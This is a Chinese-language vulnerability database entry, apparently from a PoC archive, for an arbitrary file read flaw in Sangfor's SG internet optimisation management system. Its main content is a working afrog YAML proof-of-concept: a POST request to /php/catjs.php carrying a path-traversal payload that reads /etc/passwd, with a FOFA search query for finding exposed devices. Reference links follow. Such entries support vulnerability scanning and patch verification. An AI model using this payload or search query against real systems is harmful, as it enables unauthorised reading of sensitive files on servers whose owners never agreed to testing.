---
title: 'sangfor-sg-catjs-fileread: 深信服 SG上网优化管理系统 catjs.php 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服SG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-sg-catjs-fileread.yaml
biupoc_url: https://poc.biu.life/ti/aOxKbh39iuXhw-XVTzrUiLUj6dUWRJik4bJc7TXJAcy074AyOVb_YZd_s3z4V_76CUIrnhrfF-2PLqzVnAKdabA5CcVlMzM0VNwNY6pemqUdolAhZpcNoTlhGWBXXDOcv_lJmBte4eKc7qoTHBcGHMYOREBABxw
references:
- https://github.com/zan8in/pocwiki/blob/main/%E6%B7%B1%E4%BF%A1%E6%9C%8DSG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F_catjs.php_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17666447.html
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/20238.16/%E6%B7%B1%E4%BF%A1%E6%9C%8DSG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcatjs.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.py
- https://www.cnblogs.com/1zzZ/p/17751166.html
- https://cn-sec.com/archives/2086007.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-SG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-catjs.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4963.html
- https://blog.csdn.net/nnn2188185/article/details/133562997
- https://github.com/xingchennb/POC-/blob/main/%E6%B7%B1%E4%BF%A1%E6%9C%8DSG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20catjs.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# sangfor-sg-catjs-fileread: 深信服 SG上网优化管理系统 catjs.php 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aOxKbh39iuXhw-XVTzrUiLUj6dUWRJik4bJc7TXJAcy074AyOVb_YZd_s3z4V_76CUIrnhrfF-2PLqzVnAKdabA5CcVlMzM0VNwNY6pemqUdolAhZpcNoTlhGWBXXDOcv_lJmBte4eKc7qoTHBcGHMYOREBABxw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服SG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深信服 SG上网优化管理系统 catjs.php 存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器上的敏感文件FOFA: title=="SANGFOR上网优化管理"

## PoC

```yaml
id: sangfor-sg-catjs-fileread

info:
  name: 深信服 SG上网优化管理系统 catjs.php 任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    深信服 SG上网优化管理系统 catjs.php 存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器上的敏感文件
    FOFA: title=="SANGFOR上网优化管理"
  reference:
    - https://mp.weixin.qq.com/s/t5DF-O5uW1Fgnc9kkAlPiQ
  tags: sangfor,fileread
  created: 2023/09/05

rules:
  r0:
    request:
      method: POST
      path: /php/catjs.php
      headers:
        Sec-Fetch-Dest: document
        Sec-Fetch-Mode: navigate
        Sec-Fetch-Site: none
      body: '["../../../../../../etc/passwd"]'
    expression: |
      response.status == 200 && 
      response.body.bcontains(b"// FILE: ../../../../../../etc/passwd")
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-sg-catjs-fileread-深信服-sg上网优化管理系统-catjs-php-任意文件读取.yaml`](../../pocs/2025/2025_sangfor-sg-catjs-fileread-深信服-sg上网优化管理系统-catjs-php-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-sg-catjs-fileread.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E6%B7%B1%E4%BF%A1%E6%9C%8DSG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F_catjs.php_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17666447.html
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/20238.16/%E6%B7%B1%E4%BF%A1%E6%9C%8DSG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcatjs.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.py
- https://www.cnblogs.com/1zzZ/p/17751166.html
- https://cn-sec.com/archives/2086007.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-SG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-catjs.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4963.html
- https://blog.csdn.net/nnn2188185/article/details/133562997
- https://github.com/xingchennb/POC-/blob/main/%E6%B7%B1%E4%BF%A1%E6%9C%8DSG%E4%B8%8A%E7%BD%91%E4%BC%98%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20catjs.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
